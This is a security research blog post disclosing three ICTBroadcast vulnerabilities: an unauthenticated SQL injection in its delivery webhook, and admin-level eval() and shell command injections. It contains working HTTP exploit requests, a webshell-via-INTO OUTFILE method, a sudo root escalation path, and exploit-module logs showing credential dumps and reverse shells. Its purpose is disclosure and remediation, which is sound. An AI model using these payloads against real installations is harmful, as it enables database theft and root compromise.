---
title: "ICTBroadcast: A Callback With No Caller ID"
source: https://www.vulncheck.com/blog/ictbroadcast-response-php-unauthenticated-sql-injection
source_host: www.vulncheck.com
clip_date: 2026-12-17T11:04:00+08:00
trace_id: edb4bf5b-f6a8-44ce-b4a0-2864267c2e69
content_hash: 458693c7503b53aceebf69acfa6b5879336d4c83ea59eecbbd1e5a28b5cc4d66
status: synced
tags: []
series: null
feed_source: VulnCheck·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43975244-d011-8127-b868-fd85de62b3a1
ioc:
  cves:
    - CVE-2025-2611
    - CVE-2026-73689
    - CVE-2026-73690
    - CVE-2026-73691
  cwes:
    - CWE-78
    - CWE-89
    - CWE-94
  hashes:
    - 21232f297a57a5a743894a0e4a801fc3
    - 3b0c1f9a7e5d24816c0b9a3e7f1d5c82
    - 5f4dcc3b5aa765d61d8327deb882cf99
  domains: []
  tools: []
  techniques: []
---

Today VulnCheck is disclosing [CVE-2026-73689](https://console.vulncheck.com/cve/CVE-2026-73689), an unauthenticated SQL injection in the delivery webhook of [ICTBroadcast](https://www.ictbroadcast.com/), the commercial voice, SMS, fax and email broadcasting platform from ICT Innovations. It is being disclosed in accordance with VulnCheck's [coordinated vulnerability disclosure policy](https://vulncheck.com/vulnerability-disclosure-policy). The same audit turned up two authenticated code execution bugs behind an admin session, an `eval()` of form fields ([CVE-2026-73690](https://console.vulncheck.com/cve/CVE-2026-73690)) and a `shell_exec()` of a request-controlled path ([CVE-2026-73691](https://console.vulncheck.com/cve/CVE-2026-73691)), and because the telephony user the product runs as ships with passwordless `sudo`, both realistically reach root. The findings were identified and exploited on 6.0.26, the release shipped in the vendor's own `ictinnovation/ictbroadcast` image (PHP 7.4, Apache, MariaDB 10.3). The vendor's 7.1.12 packages still carry the same code, and the 7.3.01 packages contain the fixes.

The audit comes down to three bugs:

-   `response.php`, the delivery webhook, takes requests with no login and pastes the spool id into SQL. Anyone who can reach it reads and writes the whole database (CVE-2026-73689, CWE-89).
-   `node.php` and `trunk.php` pass form fields to `eval()`. An administrator runs PHP as the telephony user (CVE-2026-73690, CWE-94).
-   `log.php` builds a shell command around a request field and prints the output. An administrator runs commands as the telephony user (CVE-2026-73691, CWE-78).

The first is the front door: it needs no account, and because the database stores passwords as unsalted MD5, the administrator hash it reads is the administrator login. The other two are what that administrator does next, and both land on a user that reaches root through `sudo`.

Telephony software loves an unauthenticated webhook, the little callback URL a carrier hits to say "your message was delivered." ICTBroadcast's is `response.php`. It authenticates the caller with an MD5 of values the caller already knows, and behind that non-gate it pastes the request straight into SQL. A callback with no caller ID, and it hands you the database.

ICTBroadcast is a niche commercial appliance deployed by call centers and messaging outfits, not a mass-market panel, so its internet footprint is correspondingly small: a [Shodan query](https://www.shodan.io/search?query=http.title%3A%22ICTBroadcast%22) for the login title returns 18 hosts, and all 18 also set the BROADCAST session cookie. VulnCheck Target Intelligence fingerprints five instances, all of them still on the installation page and never configured. On a population that small even a couple of honeypots or parked instances move the number, so read it as about twenty deployments rather than a census. The exposure is low; the impact per host is the entire database with no login.

## Why this box

ICTBroadcast is autodialer and broadcasting software: you load contact lists, build campaigns across voice, SMS, fax and email, wire it to SIP gateways, and it drives Asterisk to place the calls. It is sold commercially and runs the familiar PHP, Apache and MySQL stack with Asterisk underneath. As it turns out, it also gets exploited: In October 2025, VulnCheck catalogued in-the-wild exploitation of ICTBroadcast [CVE-2025-2611](https://console.vulncheck.com/cve/CVE-2025-2611), a Chocapikk-discovered command injection that was added to VulnCheck KEV roughly two months after its [disclosure](https://www.vulncheck.com/advisories/ictbroadcast-unauthenticated-session-cookie-rce), when our Canary fleet [began recording activity](https://www.vulncheck.com/blog/ictbroadcast-kev).

The reason it is a more interesting target than yet another GitHub PHP app is that its core ships ionCube-encoded. The page controllers, `response.php`, `node.php`, `log.php`, are plain PHP, but the library they all lean on is not: `lib/lib.php`, the dialplan, gateway and per-channel libraries, the campaign daemon, the installer and the license enrollment page, eleven files in total, are ionCube loader stubs. That is where `input_get()`, the permission check `can_access()` and the shell helpers live. You can read a controller passing `input_get('sid')` into a query, but not what `input_get()` does to the value on the way, and that is the question that decides whether a concatenation is a bug. In an era where every open-source codebase is being ground down by AI-assisted auditing, encoded commercial appliances are where the older, less-trodden bugs still live: fewer eyes get in, so the bugs that are there have been there longer.

## Reading the code

ionCube compiles PHP to proprietary bytecode and wraps it in a loader that decodes it at runtime. The loader here is an old, stripped v13.3.1 build for PHP 7.4 with no public decompiler. The runtime is the way in: when the loader decodes an encoded file, the op_arrays it produces are the real opcodes, and a loader coaxed into dumping rather than running them hands the bytecode back. I extended my ionCube tooling from the v15.5 case down to this stripped v13.3.1 loader, materializing the static data, unscrambling the oplines, and recovering opcode numbers from the handler pointers, and got, per file, an exact op_array disassembly plus a best-effort PHP reconstruction. That covers the eleven encoded files. The controller snippets below are abridged from the plain files shipped in the package; what the recovered library adds is the answer about the helpers they call: `input_get()` returns the request value with no filtering, and `can_access()` is simply never reached on the webhook path.

With the tree readable, it was an ordinary source review: find where request data enters, follow it to a sink, and see what escaping sits in between. Three times, nothing did.

## The root that comes for free: sudoers.d/asterisk

Before the bugs, the fact that turns two of them from "RCE as the web user" into "root." ICTBroadcast runs as the `asterisk` user (uid 990), and it ships a sudoers drop-in that grants that user passwordless `sudo` for a handful of system binaries:

```md
# /etc/sudoers.d/asterisk
asterisk ALL=(ALL) NOPASSWD: /bin/systemctl, /usr/sbin/asterisk, /etc/init.d/*
```

`sudo systemctl` with an attacker-defined unit is a root shell. So any code execution that lands as `asterisk`, which is every RCE in this post, is one `sudo` away from root. CVE-2026-73690 and CVE-2026-73691 are "only" code execution as the telephony user, but the telephony user is root-on-demand, and the fax path in CVE-2026-73691 does not even need the trick: it already runs its command through a `/usr/bin/sudo` wrapper.

## A callback with no caller ID (CVE-2026-73689, CWE-89)

`response.php` is the webhook carriers and gateways call back to report delivery status and inbound messages. It needs no session and never asks the permission layer. Requests are dispatched by `lib/lib.php`, and `response.php` routes straight into `response_navigate()` without the `can_access()` check that guards the authenticated pages:

```php
// response.php
if (empty($stop_self_processing)) {
    include_once "lib/lib.php";
    request_navigate('response');   // no session, no permission check
    exit();
}
function response_navigate() {
    switch (input_get('action')) {
        case 'click': case 'key': default:
            $data = array(
                'spool_id' => input_get('sid'),
                'name'     => input_get('name'),
                'data'     => input_get('data'),
                'hash'     => input_get('hash'), ...);
            $result = response_validate($data);
            if ($result != false) { $result = response_submit($data); }
            input_set('action', ($result) ? 'list' : 'failed');
            response_navigate();     // 'list' echoes "OK", 'failed' echoes "Failed"
    }
}
```

There is a guard, but it is not authentication. It is a plain MD5 of values the caller already controls:

```php
// response.php :: response_validate()
$test_hash = md5('ict' . trim($form['name']) . trim($form['spool_id']));
if (trim($form['hash']) == $test_hash) { ... accepted ... }
```

`name`, `spool_id` and `hash` all come from the request, so the caller computes `md5('ict'.$name.$spool_id)` and sends it. The gate stops nothing. Past it, `spool_id` is concatenated straight into a query:

```php
// response.php :: response_submit()
$query  = "SELECT campaign_id FROM spool WHERE spool_id=" . $editForm['spool_id'];   // raw
$result = mysql_query($query);
```

`input_get()` does no filtering and `mysql_query()` is a thin wrapper over `mysqli_query()`, so this is a classic single-statement injection. No stacking, which does not matter, because UNION, subqueries and boolean tests all work.

### A free boolean oracle

`response_submit()` succeeds only when the `SELECT` yields a usable row, and `response_navigate()` echoes `OK` or `Failed` accordingly. That is a content-based boolean oracle with no timing. Because the gate is `md5('ict' . name . spool_id)` and the `spool_id` carries the payload, the client just recomputes the hash for each probe:

```md
GET /response.php?action=click&name=probe7f3&data=x&sid=0 OR (ASCII(SUBSTRING((SELECT passwd FROM usr WHERE usr_id=1),1,1))=49)&hash=3b0c1f9a7e5d24816c0b9a3e7f1d5c82 HTTP/1.1
Host: ictbroadcast.example.com
```

The response body is the whole oracle, `OK` when the injected condition is true and `Failed` when it is false:

```md
HTTP/1.1 200 OK
Content-Type: text/html

OK
```

One wrinkle: a true condition makes the handler `INSERT` a `spool_result` row, and `response_validate()` then rejects a later request that reuses the same `(spool_id, name)` as a duplicate. So each probe needs a `name` that is unique across runs. Prefix a per-run random tag (as `probe7f3` above) and the constraint disappears.

### Not just reads

The same unauthenticated file has more of the same. The click and key actions read through the `SELECT` above. The delivery action writes: its `UPDATE spool` ends with the same raw spool id. The inbound action does both, with a `SELECT did_called(...)` and an `INSERT INTO contact_dnc`.

The inbound branch takes the caller number (`source`) and the dialed number (`destination`) straight off the request and into `mysql_query()` unescaped as well.

### What comes out, and where it goes

The dump is the whole database: `usr` (operator and administrator logins), `config` (gateway and SIP secrets), `spool` and CDR, and the contact lists. The detail that makes it bite is the password storage: `usr.passwd` is a `varchar(32)` holding `MD5(plaintext)`, unsalted, so `MD5("test")` matches a stored hash directly. The administrator hash you read is the administrator hash you crack.

From there, two realistic paths reach code execution. The first is the credential route: dump `usr.passwd`, crack it (unsalted MD5 is rainbow-table food), log in as an administrator, and use CVE-2026-73690 or CVE-2026-73691 below. The second is `INTO OUTFILE`, on installs where the database account holds the global `FILE` privilege. That is not the stock configuration: the installer scopes `GRANT ALL PRIVILEGES` to the application database only, with no `FILE`, and the single-statement `mysqli_query` sink rules out the stacked-query and UDF tricks that would otherwise reach code from a plain read. But the product's own maintenance script `db/clean/34_trash.php` tells operators to `GRANT FILE ON *.* TO 'myuser'@'localhost'` for its `INTO OUTFILE` backup, and where that was done, `wwwroot/file/document/` is mode 0777 and serves PHP, so `... UNION SELECT 0x<webshell> INTO OUTFILE '.../file/document/x.php'` is a direct unauthenticated webshell, verified end to end as `uid=asterisk`.

## eval() the form (CVE-2026-73690, CWE-94)

The node editor and the trunk editor have multi-select "flag" fields that are supposed to hold numeric bitmask constants. The code joins the submitted values with `|` and hands the result to `eval()`:

```php
// node.php :: node_submit()
if (is_array($editForm['gateway_flag'])) {
    $gateway_equ = implode('|', $editForm['gateway_flag']);
    eval('$gateway_flag=' . $gateway_equ . ';');       // form values eval'd
}

// trunk.php :: trunk_submit()  - identical pattern on service_flag[]
```

The intended input is `gateway_flag[]=1&gateway_flag[]=2`, giving `eval('$gateway_flag=1|2;')`. Nothing checks that the values are numeric; `node_validate()` only verifies that `name` is non-empty and unique, so `gateway_flag[]=system('id')` produces `eval('$gateway_flag=system('id');')` and runs it:

```md
POST /node.php?action=insert HTTP/1.1
Host: ictbroadcast.example.com
Cookie: BROADCAST=admin-session; ictbroadcast=admin-login
Content-Type: application/x-www-form-urlencoded

editForm[name]=x&editForm[gateway_flag][]=system('id');exit
```

The `;exit` stops the script right after the command, before `node_submit()` reaches its `INSERT`, so the exploit is idempotent and leaves no rows behind. The eval result is not reflected, so to recover output the payload writes into `file/document/` (0777, web-served) and the file is fetched and unlinked afterward. Verified end to end as `uid=990(asterisk)`, which `sudo` s to root as above. Three fields, two files, one bug.

## The log viewer that runs your shell (CVE-2026-73691, CWE-78)

The campaign-log viewer builds a shell command around a request-controlled campaign id and, helpfully for an attacker, reflects the output back in the page:

```php
// log.php :: log_campaign_view()  - reached via action=campaign_view
$campaign_id = $editForm['campaign_id'];
$log = shell_exec("cat /usr/ictbroadcast/logs/campaign-$campaign_id/daemon.log");
$form['info']['designer']['#value'] = '<pre>' . $log . ' </pre>';   // output reflected
```

`$editForm` comes from `input_get('editForm', ...)`, so `editForm[campaign_id]` is attacker-controlled and lands in `shell_exec` unescaped, with the result rendered inside `<pre>`. That is not a blind sink, it is a shell whose answers come straight back:

```md
GET /log.php?action=campaign_view&full=1&editForm[campaign_id]=x; id; echo DONE HTTP/1.1
Host: ictbroadcast.example.com
Cookie: BROADCAST=admin-session; ictbroadcast=admin-login
```

```md
HTTP/1.1 200 OK
Content-Type: text/html

...<pre>uid=990(asterisk) gid=987(asterisk) groups=987(asterisk),991(dahdi)
DONE </pre>...
```

No state is written, so it is idempotent by construction. Verified end to end as `uid=990(asterisk)`. The same defect class appears in three more handlers, each guarded behind some application state rather than reflected: `contact.php` (`target_group`) and `contact_group.php` (`contact_group_id`) concatenate a request field into the cnam-daemon command, and `document.php` builds a Ghostscript command around a fax document path and runs it through `sys_exec`, which prefixes `/usr/bin/sudo`, so that path reaches root directly wherever sudoers allows the telephony user, no `systemctl` trick required. `log.php` is the clean standalone demonstration; the other three are the same root cause at different sinks.

## End to end

The three bugs compose into exactly the arc you would run on a real engagement. Start unauthenticated: hit `response.php`, forge the MD5, and read `usr.passwd` through the boolean oracle. The hashes are unsalted MD5, so crack the administrator's and log in. As admin, hit `node.php` with a `gateway_flag[]=system(...)` payload (CVE-2026-73690) or `log.php` with a `campaign_id` payload (CVE-2026-73691) for a shell as `asterisk`, then `sudo systemctl` to root. Or, on a `FILE` -enabled install, skip the middle entirely: the same SQL injection writes a webshell through `INTO OUTFILE` and you are `asterisk` from the first request. Anonymous on the network to root on the box, and the only credential involved is one the target handed to their own database.

VulnCheck's Initial Access Intelligence team turned all three into self-contained [go-exploit](https://github.com/vulncheck-oss/go-exploit) modules. The CVE-2026-73689 module fingerprints ICTBroadcast, confirms the boolean oracle on the `response.php` spool id, then reads the server metadata and the operator credentials through the injection, and probes the database account's `FILE` privilege to flag the installs where the same injection reaches code execution. On a stock target it is a full unauthenticated database read:

```md
chocapikk@pwntoaster:~/feed/cve-2026-73689$ ./build/cve-2026-73689_linux-amd64 -v -e -rhost 172.25.0.2 -rport 80 -count 2
time=2026-12-15T08:25:31.689+01:00 level=STATUS msg="Starting target" index=0 host=172.25.0.2 port=80 ssl=false "ssl auto"=false
time=2026-12-15T08:25:31.689+01:00 level=STATUS msg="Validating ICT Innovations ICTBroadcast target" host=172.25.0.2 port=80
time=2026-12-15T08:25:31.707+01:00 level=SUCCESS msg="Target verification succeeded!" host=172.25.0.2 port=80 verified=true
time=2026-12-15T08:25:31.833+01:00 level=STATUS msg="Boolean oracle confirmed on the response.php sid parameter"
time=2026-12-15T08:25:38.953+01:00 level=SUCCESS msg="database version : 10.3.39-MariaDB"
time=2026-12-15T08:25:46.490+01:00 level=SUCCESS msg="current user     : myuser@localhost"
time=2026-12-15T08:25:52.251+01:00 level=SUCCESS msg="database         : ictbroadcast"
time=2026-12-15T08:25:54.358+01:00 level=SUCCESS msg="secure_file_priv : NULL"
time=2026-12-15T08:25:54.428+01:00 level=SUCCESS msg="FILE privilege   : no"
time=2026-12-15T08:25:54.428+01:00 level=STATUS msg="Reading up to 2 operator rows from the usr table"
time=2026-12-15T08:26:11.071+01:00 level=SUCCESS msg="usr[0] : admin:21232f297a57a5a743894a0e4a801fc3"
time=2026-12-15T08:26:27.683+01:00 level=SUCCESS msg="usr[1] : user:5f4dcc3b5aa765d61d8327deb882cf99"
time=2026-12-15T08:26:27.683+01:00 level=SUCCESS msg="Wrote 244 bytes to 172.25.0.2_80_ictbroadcast.txt"
time=2026-12-15T08:26:27.683+01:00 level=SUCCESS msg="Exploit successfully completed" exploited=true
```

The two hashes are unsalted MD5 (`21232f297a57a5a743894a0e4a801fc3` is `admin`, `5f4dcc3b5aa765d61d8327deb882cf99` is `password`), so they crack offline in seconds: the read is the foothold for the two authenticated modules below, both of which take the recovered `admin` login and return a shell as the telephony user.

The CVE-2026-73690 module authenticates, then submits `editForm[gateway_flag][]` through `node.php?action=insert` so the `eval` sink runs a reverse-shell payload detached with `setsid`; `-command` instead runs a single command and reads its stdout and stderr back through the `file/document/` drop:

```md
chocapikk@pwntoaster:~/feed/cve-2026-73690$ ./build/cve-2026-73690_linux-amd64 -v -e -rhost 172.25.0.2 -rport 80 -username admin -password admin -lhost 172.25.0.1 -lport 4461 -c2 SimpleShellServer
time=2026-12-14T23:43:48.384+01:00 level=STATUS msg="Starting listener on 172.25.0.1:4461"
time=2026-12-14T23:43:48.385+01:00 level=STATUS msg="Starting target" index=0 host=172.25.0.2 port=80 ssl=false "ssl auto"=false
time=2026-12-14T23:43:48.385+01:00 level=STATUS msg="Validating ICT Innovations ICTBroadcast target" host=172.25.0.2 port=80
time=2026-12-14T23:43:48.416+01:00 level=SUCCESS msg="Target verification succeeded!" host=172.25.0.2 port=80 verified=true
time=2026-12-14T23:43:48.545+01:00 level=SUCCESS msg="Authenticated as admin"
time=2026-12-14T23:43:48.592+01:00 level=SUCCESS msg="Caught new shell from 172.25.0.2:60080"
time=2026-12-14T23:43:48.592+01:00 level=STATUS msg="Active shell from 172.25.0.2:60080"
time=2026-12-14T23:43:48.596+01:00 level=STATUS msg="Waiting a maximum of 30 seconds for the shell"
time=2026-12-14T23:43:48.596+01:00 level=SUCCESS msg="Exploit successfully completed" exploited=true
id
uid=990(asterisk) gid=987(asterisk) groups=987(asterisk),991(dahdi)
exit
time=2026-12-14T23:43:56.396+01:00 level=STATUS msg="C2 received shutdown, killing server and client sockets for shell server"
time=2026-12-14T23:43:56.396+01:00 level=STATUS msg="Connection closed for shell server: 172.25.0.2:60080"
time=2026-12-14T23:43:56.397+01:00 level=STATUS msg="C2 server exited"
```

The CVE-2026-73691 module authenticates and drives the same reverse shell through the `log.php` campaign-log command injection, where `editForm[campaign_id]` lands in `shell_exec`:

```md
chocapikk@pwntoaster:~/feed/cve-2026-73691$ ./build/cve-2026-73691_linux-amd64 -v -e -rhost 172.25.0.2 -rport 80 -username admin -password admin -lhost 172.25.0.1 -lport 4471 -c2 SimpleShellServer
time=2026-12-14T23:44:38.978+01:00 level=STATUS msg="Starting listener on 172.25.0.1:4471"
time=2026-12-14T23:44:38.979+01:00 level=STATUS msg="Starting target" index=0 host=172.25.0.2 port=80 ssl=false "ssl auto"=false
time=2026-12-14T23:44:38.979+01:00 level=STATUS msg="Validating ICT Innovations ICTBroadcast target" host=172.25.0.2 port=80
time=2026-12-14T23:44:39.006+01:00 level=SUCCESS msg="Target verification succeeded!" host=172.25.0.2 port=80 verified=true
time=2026-12-14T23:44:39.092+01:00 level=SUCCESS msg="Authenticated as admin"
time=2026-12-14T23:44:39.120+01:00 level=SUCCESS msg="Caught new shell from 172.25.0.2:45314"
time=2026-12-14T23:44:39.120+01:00 level=STATUS msg="Active shell from 172.25.0.2:45314"
time=2026-12-14T23:44:39.153+01:00 level=STATUS msg="Waiting a maximum of 30 seconds for the shell"
time=2026-12-14T23:44:39.154+01:00 level=SUCCESS msg="Exploit successfully completed" exploited=true
id
uid=990(asterisk) gid=987(asterisk) groups=987(asterisk),991(dahdi)
exit
time=2026-12-14T23:44:46.985+01:00 level=STATUS msg="C2 received shutdown, killing server and client sockets for shell server"
time=2026-12-14T23:44:46.985+01:00 level=STATUS msg="Connection closed for shell server: 172.25.0.2:45314"
time=2026-12-14T23:44:46.985+01:00 level=STATUS msg="C2 server exited"
```

Both land as `uid=990(asterisk)`; one `sudo systemctl` with an attacker-defined unit turns that into root.

## What was and was not shown

-   Everything was run on 6.0.26, in the vendor's `ictinnovation/ictbroadcast` image. The 7.1.12 and 7.3.01 packages were compared with it file by file and were not run.
-   The affected range is given in package versions. The vendor's website uses other numbers (7.4, 7.5) and I could not map them to the packages.
-   In 7.3.01 the webhook hash check moved into a helper in the encoded library, which was not reviewed. I did not check whether the unsalted MD5 password storage changed.
-   The `INTO OUTFILE` path to a webshell needs the global `FILE` privilege, which the stock install does not grant. It was verified on a lab where the vendor's own maintenance instructions had been followed.

## Timeline

-   **2026-08-16**: Findings identified during an ICTBroadcast 6.0.26 audit (ionCube bytecode recovery) and reproduced end to end in the vendor docker lab
-   **2026-08-17**: Reported to VulnCheck; CVE-2026-73689, CVE-2026-73690 and CVE-2026-73691 provisionally allocated through the VulnCheck CNA; vendor coordination initiated
-   **2026-08-31**: Vendor builds the ICTBroadcast 7.3.01 packages, whose source comments reference the three CVE IDs
-   **2026-09-08**: Vendor fixes reviewed and confirmed
-   **2026-12-15**: Coordinated-disclosure deadline
-   **2026-12-16**: Public disclosure
-   Vendor fix: ICTBroadcast 7.3.01. The last vulnerable package examined is 7.1.12.

## Fixed in 7.3.01

ICT Innovations fixed all three in the 7.3.01 packages, built on 2026-08-31. `response.php` now casts `sid` and `type` to integers before they reach SQL. `node.php` and `trunk.php` fold the flag arrays arithmetically and no longer call `eval()`. `log.php`, `contact.php` and `contact_group.php` cast their ids to integers before building the shell command, and `document.php` keeps only a safe basename. The last vulnerable package I have is 7.1.12, from October 2025, where the affected files are unchanged from 6.0.26.

For reference, this is what the root-cause fix looks like. CVE-2026-73689 and CVE-2026-73691 are the same root cause as most injection bugs, request data concatenated into an interpreter string, and the same fix: bind parameters instead of building SQL by concatenation (the framework already ships a placeholder form, `db_query($table, "... %spool_id% ...", array(...))`; use it in `response_submit`, the delivery handler and the inbound handlers), and never concatenate a request field into a shell command (resolve `campaign_id` to an integer, or read the log file in PHP instead of shelling out). For CVE-2026-73690, form values must not reach `eval()` at all: parse the bitmask numerically, for example `array_sum(array_map('intval', (array)$editForm['gateway_flag']))`, and reject anything non-numeric.

Two systemic issues make everything worse and should be fixed alongside: stop storing passwords as unsalted MD5, and stop treating `md5('ict'.$name.$spool_id)` as authentication. If `response.php` must stay open for carrier callbacks, bind it to a per-spool HMAC with a server-side secret and restrict it by source. The shipped maintenance script should not tell operators to grant global `FILE`, the 0777 uploads directory should not also execute PHP, and the telephony user should not carry blanket passwordless `sudo`.

## Takeaway

One unauthenticated bug does the heavy lifting, and it is not an exotic one: a spool id pasted into a `SELECT` behind a gate that authenticates the caller with a hash the caller computes. The lesson is what "authentication" was standing in for. `md5('ict'.$name.$spool_id)` is a checksum built entirely from request fields, so it proves the caller can run MD5, nothing more, and everything behind it inherited that non-guarantee: the SQL sink was never escaped, the passwords were never salted, and a webhook meant for carriers became a database dump for anyone. A shared secret would have made the gate real; the product shipped a shared algorithm instead.

Operators running ICTBroadcast should keep `response.php` off the public internet or in front of an allowlist restricted to their carriers' source ranges, and treat any install older than 7.3.01 as full-database-readable by an anonymous client until it is upgraded. The vendor's website and its packages do not use the same version numbers, so check the installed package (`rpm -q ictbroadcast`, or `/usr/ictbroadcast/VERSION.TXT`) and not the edition number shown on the site.

**Further reading:** For another VulnCheck Initial Access Intelligence deep-dive into a closed-source, ionCube-encoded appliance, read [FileRun: When Your File Manager Runs Your Files](https://vulncheck.com/blog/filerun-thumbnail-command-injection-rce).

## About VulnCheck

VulnCheck empowers organizations to transcend the challenges of vulnerability prioritization. Our suite of solutions provides product managers, PSIRT teams, and threat hunters with the tools required for accelerated, high-precision operations and infinite efficiency.

Recognizing the industry-wide necessity for superior data velocity and accuracy, we deliver high-fidelity insights to the market. We remain committed to surfacing critical intelligence on vulnerability exploitation and emerging trends, leveraging our unique dataset to support the practitioner community.

To deepen your understanding of these threats, [VulnCheck Exploit & Vulnerability Intelligence](https://vulncheck.com/product/exploit-intelligence) provides comprehensive coverage of global threat actors. Register for a demo to explore our intelligence today.
